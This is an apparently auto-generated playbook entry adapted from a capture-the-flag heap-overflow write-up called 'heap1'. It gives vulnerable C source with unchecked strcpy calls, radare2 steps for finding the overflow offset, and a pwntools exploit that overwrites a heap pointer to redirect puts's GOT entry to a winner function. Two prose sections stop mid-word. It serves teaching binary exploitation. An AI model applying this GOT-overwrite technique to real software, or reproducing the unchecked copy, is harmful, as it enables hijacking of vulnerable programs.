# heap1

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9D824137A63BA765`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/heap/heap-overflow/heap1.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/heap/heap-overflow/heap1.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This program: Allocates a chunk on the heap for the heapStructure Allocates another chunk on the heap for the name of that heapStructure Repeats the process with another heapStructure Copies the two command-line arguments to the name variables of the heapStructures Prints something

## Concept

This program: Allocates a chunk on the heap for the heapStructure Allocates another chunk on the heap for the name of that heapStructure Repeats the process with another heapStructure Copies the two command-line arguments to the name variables of the heapStructures Prints something

## Objective

Reproduce the documented solution for heap1 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Source
- Regular Execution
- Exploitation
- Final Exploit

## Tools

python, pwntools, checksec, radare2

## Phases

### exploitation: Source

Perform the documented Source step.

```c
#include 
#include 
#include 
#include 
#include 

struct heapStructure {
  int priority;
  char *name;
};

int main(int argc, char **argv) {
  struct heapStructure *i1, *i2;

  i1 = malloc(sizeof(struct heapStructure));
  i1->priority = 1;
  i1->name = malloc(8);

  i2 = malloc(sizeof(struct heapStructure));
  i2->priority = 2;
  i2->name = malloc(8);

  strcpy(i1->name, argv[1]);
  strcpy(i2->name, argv[2]);

  printf("and that's a wrap folks!\n");
}

void winner() {
  printf(
      "Congratulations, you've completed this level @ %ld seconds past the "
      "Epoch\n",
      time(NULL));
}
```

### analysis: Regular Execution

Let's break on and after the first strcpy. As we expected, we have two pairs of heapStructure and name chunks. We know the strcpy will be copying into wherever name points, so let's read the contents of the first heapStructure. Maybe this will give us a clue. Look! The name pointer points to the name chunk! You can see the value 0x602030 being stored. This isn't particularly a revelation in itself - after all, we knew there was a pointer in the chunk. But now we're certain, and we can _definitel

**Expected:** $ r2 -d -A heap1 AAAA BBBB

### exploitation: Exploitation

The plan, therefore, becomes: Pad until the location of the pointer Overwrite the pointer with the GOT address of a function Set the second parameter to the address of winner Next time the function is called, it will call winner But what function should we overwrite? The only function called after the strcpy is printf, according to the source code. And if we overwrite printf with winner it'll just recursively call itself forever. Luckily, compilers like gcc compile printf as puts if there are no

**Expected:** $ r2 -d -A heap1
$ s main; pdf
[...]
0x004006e6      e8f5fdffff     call sym.imp.strcpy         ; char *strcpy(char *dest, const char *src)
0x004006eb      bfa8074000     mov edi, str.and_that_s_a_wrap_folks ; 0x4007a8 ; "and that's a wrap folks!"
0x004006f0      e8fbfdffff     call sym.imp.puts
...
$ ragg2 -P 200 -r
AABAA...
...
$ r2 -d -A heap1 AAABAA... 0000
...
[0x004006cd]> wopO 0x41415041414f4141
40

### exploitation: Final Exploit

Again, null bytes aren't allowed in parameters so you have to remove them.

```python
from pwn import *

elf = context.binary = ELF('./heap1', checksec=False)

param1 = (b'A' * 40 + p64(elf.got['puts'])).replace(b'\x00', b'')
param2 = p64(elf.sym['winner']).replace(b'\x00', b'')

p = elf.process(argv=[param1, param2])

print(p.clean().decode('latin-1'))
```

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/heap/heap-overflow/heap1.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/heap/heap-overflow/heap1.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
